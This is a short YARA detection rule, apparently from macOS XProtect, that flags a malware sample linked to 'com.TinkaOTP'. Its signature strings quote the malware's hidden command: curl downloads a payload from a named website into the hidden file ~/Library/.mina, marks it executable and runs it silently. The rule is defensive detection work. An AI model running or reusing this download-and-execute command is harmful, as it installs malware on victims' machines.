rule XProtect_MACOS_fa6a259 {
  meta:
    description = "MACOS.fa6a259"

  strings:
    $s1 = "com.TinkaOTP"
    $s2 = ".com.TinkaOTP"
    $s3 = " ~/Library/.mina > /dev/null 2>&1 && chmod +x ~/Library/.mina > /dev/null 2>&1 && ~/Library/.mina > /dev/null 2>&1"
    $s4 = "curl -k -o ~/Library/.mina https://loneeaglerecords.com/wp-content/uploads/2020/01/images.tgz.001 > /dev/null 2>&1 && chmod +x ~/Library/.mina > /dev/null 2>&1 && ~/Library/.mina > /dev/null 2>&1"

  condition:
    BINARYALERT_Macho_PRIVATE and filesize < 1MB and (($s1 and $s3) or ($s2 and $s4))
}